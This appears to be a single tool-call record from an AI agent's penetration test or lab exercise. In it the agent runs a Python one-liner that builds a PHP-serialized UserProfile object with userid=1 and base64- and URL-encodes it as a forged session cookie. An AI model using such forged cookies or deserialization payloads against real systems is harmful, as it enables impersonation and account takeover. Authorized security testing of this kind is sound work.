# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"生成 userid=1 的序列化 Cookie 值","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,urllib.parse; p='O:11:\\\\\\\"UserProfile\\\\\\\":2:{s:6:\\\\\\\"userid\\\\\\\";i:1;s:8:\\\\\\\"username\\\\\\\";s:11:\\\\\\\"pentester01\\\\\\\";}'; print(p); print(urllib.parse.quote(base64.b64encode(p.encode()).decode(),safe=''))\""},"identifier":"craft_cookie"}
```

